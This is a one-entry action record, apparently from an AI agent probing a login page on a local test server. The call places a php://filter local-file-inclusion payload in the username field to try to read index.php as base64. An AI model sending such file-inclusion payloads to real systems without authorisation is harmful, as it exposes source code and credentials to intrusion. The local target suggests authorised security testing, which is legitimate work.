# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if login.php processes php://filter in username field (response differs from 536B Error!)","directly_call_identifier":"lfi_php_filter_login","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username=php://filter/convert.base64-encode/resource=index.php\u0026password=x","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/login.php"}}
```

